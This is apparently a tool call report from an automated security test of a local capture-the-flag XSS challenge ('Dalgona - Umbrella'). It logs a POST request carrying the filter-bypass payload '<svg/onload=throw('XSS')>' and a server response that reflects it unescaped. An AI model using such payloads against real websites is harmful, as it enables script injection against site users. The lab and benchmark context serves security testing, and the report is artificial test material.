# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: xss_no_ac_svg_onload_throw_byp
- **Call ID**: 3EL058XWPSiv57KmsUmNnHzW9dh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: flag
method: POST
post-params: name=<svg/onload=throw('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32786/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32786/page)
[info] request packet (290 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32786
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 46
Content-Type: application/x-www-form-urlencoded

name=%3Csvg%2Fonload%3Dthrow%28%27XSS%27%29%3E
[info] remote 127.0.0.1:32786 is open
[info] dns: 166ns, connect: 173.554µs, server: 3.764501ms, total: 4.583055ms
[info] response: HTTP/1.0 200 OK (body size: 993)
[info] request packet [size:290] saved to /home/djx/yakit-projects/temp/http-request-3472221066.txt
[info] response packet [size:1148] saved to /home/djx/yakit-projects/temp/http-response-4114065745.txt
[info] response packet (1148 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:25:57 GMT
Content-Length: 993


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss32.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form" method="post">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'a'</div>
                    
                    <br>
                    <textarea name=name cols=50 rows=20 placeholder="Enter your name..."></textarea>
                    <svg/onload=throw('XSS')>
                    <br>
                    <input type=submit value="Submit">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
